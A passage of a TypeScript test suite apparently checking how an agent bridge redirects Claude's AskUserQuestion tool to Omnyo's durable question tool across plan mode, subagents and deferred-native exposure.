      const [clientTransport, serverTransport] =
        InMemoryTransport.createLinkedPair();

      await server.instance.connect(serverTransport);
      const client = new Client({ name: "test", version: "1.0.0" });
      await client.connect(clientTransport);

      return client;
    }

    it("sends Claude's questions to Omnyo's durable tool outside plan mode", async () => {
      const threadId = "thread-durable-question";
      await startQuestionThread(threadId, [durableQuestionTool]);

      expect(env.latestOptions().allowedTools).toEqual([omnyoQuestionToolName]);
      await expect(
        questionDenial({ toolName: "AskUserQuestion" }),
      ).resolves.toBe(omnyoRedirect);
      await expect(
        questionDenial({
          toolName: "AskUserQuestion",
          permissionMode: "bypassPermissions",
        }),
      ).resolves.toBe(omnyoRedirect);
      await expect(
        questionDenial({ toolName: omnyoQuestionToolName }),
      ).resolves.toBeNull();

      const client = await connectBridgeTools();
      void client.callTool({
        name: "AskUserQuestion",
        arguments: createBridgeUserQuestionInput(),
      });
      await env.waitForBridgeRequest(
        (m) => m.method === BRIDGE_INBOUND_REQUEST_METHODS.toolCall,
      );
      expect(env.session.messages.some(isUserQuestionInteraction)).toBe(false);
      await env.stop(threadId);
    });

    it("keeps questions in the turn in plan mode, including plan mode Claude entered itself", async () => {
      const threadId = "thread-self-plan-question";
      await startQuestionThread(threadId, [durableQuestionTool]);

      await expect(
        questionDenial({
          toolName: "AskUserQuestion",
          permissionMode: "plan",
        }),
      ).resolves.toBeNull();
      await expect(
        questionDenial({
          toolName: omnyoQuestionToolName,
          permissionMode: "plan",
        }),
      ).resolves.toBe(planRedirect);
      await env.stop(threadId);
    });

    it("blocks on questions during a /plan turn and redirects again once the plan is approved", async () => {
      const threadId = "thread-plan-question";
      await startQuestionThread(threadId, [durableQuestionTool]);

      const turnPromise = env.session.startTurn({
        threadId,
        providerThreadId: threadId,
        input: planCommandInput("plan a README"),
        options: claudeOptions("accept-edits-ask", {
          providerOptions: { claudeCodePermissionMode: "plan" },
        }),
      });

      expect(await readNextPromptText(env.latestCall())).toBe("plan a README");
      await turnPromise;
      expect(env.queries).toHaveLength(1);
      expect(env.queries[0]?.setPermissionMode).toHaveBeenCalledWith("plan");
      await expect(
        questionDenial({ toolName: "AskUserQuestion" }),
      ).resolves.toBeNull();
      await expect(
        questionDenial({ toolName: omnyoQuestionToolName }),
      ).resolves.toBe(planRedirect);

      const { questionRequest } = await env.forwardAskUserQuestion({
        toolUseID: "tool-plan-question",
      });

      expect(questionRequest.id).toBeDefined();

      const planPromise = env.canUseTool()(
        "ExitPlanMode",
        { plan: "# Plan" },
        {
          requestId: "control-request",
          signal: new AbortController().signal,
          toolUseID: "tool-plan",
        },
      );

      const approvalReq = await env.waitForBridgeRequest(isApprovalInteraction);
      env.respond(approvalReq.id, {
        decision: "allow_once",
        grantedPermissions: null,
      });
      await expect(planPromise).resolves.toMatchObject({ behavior: "allow" });
      await env.flushWork();
      await expect(
        questionDenial({ toolName: "AskUserQuestion" }),
      ).resolves.toBe(omnyoRedirect);
      await env.stop(threadId);
    });

    it("keeps Claude's blocking question tool when Omnyo offers no durable tool, and stops subagents from asking", async () => {
      const threadId = "thread-native-question";
      await startQuestionThread(threadId, [
        {
          name: "probe_tool",
          description: "Probe tool",
          inputSchema: { type: "object", properties: {} },
        },
      ]);

      await expect(
        questionDenial({ toolName: "AskUserQuestion" }),
      ).resolves.toBeNull();
      await expect(
        questionDenial({ toolName: omnyoQuestionToolName, agentId: "agent-1" }),
      ).resolves.toBe(
        "Subagents cannot ask the user. Return the question to the main agent.",
      );

      const { questionRequest } = await env.forwardAskUserQuestion({
        toolUseID: "tool-native-question",
      });

      expect(questionRequest.id).toBeDefined();
      await env.stop(threadId);
    });

    it("preserves redirects, subagent denial, and tool forwarding when AskUserQuestion is deferred-native", async () => {
      const threadId = "thread-deferred-question";

      await startQuestionThread(threadId, [
        {
          ...durableQuestionTool,
          exposure: "deferred-native",
          searchHint: "ask user decision question",
        },
      ]);

      expect(env.latestOptions().allowedTools).toEqual([omnyoQuestionToolName]);
      await expect(
        questionDenial({ toolName: "AskUserQuestion" }),
      ).resolves.toBe(omnyoRedirect);
      await expect(
        questionDenial({
          toolName: omnyoQuestionToolName,
          permissionMode: "plan",
        }),
      ).resolves.toBe(planRedirect);
      await expect(
        questionDenial({ toolName: omnyoQuestionToolName, agentId: "agent-1" }),
      ).resolves.toBe(
        "Subagents cannot ask the user. Return the question to the main agent.",
      );
      await expect(
        questionDenial({ toolName: omnyoQuestionToolName }),
      ).resolves.toBeNull();

      const client = await connectBridgeTools();
      const listed = await client.listTools();

      expect(listed.tools[0]?._meta).toEqual({
        "anthropic/searchHint": "ask user decision question",
      });

      const toolCallPromise = client
        .callTool({
          name: "AskUserQuestion",
          arguments: createBridgeUserQuestionInput(),
        })
        .catch(() => undefined);

      const toolCallReq = await env.waitForBridgeRequest(
        (m) => m.method === BRIDGE_INBOUND_REQUEST_METHODS.toolCall,
      );

      env.respond(toolCallReq.id, {
        success: true,
        contentItems: [{ type: "inputText", text: '{"answers":{}}' }],
      });
      await toolCallPromise;
      await client.close();
      await env.stop(threadId);
    });
  });
});
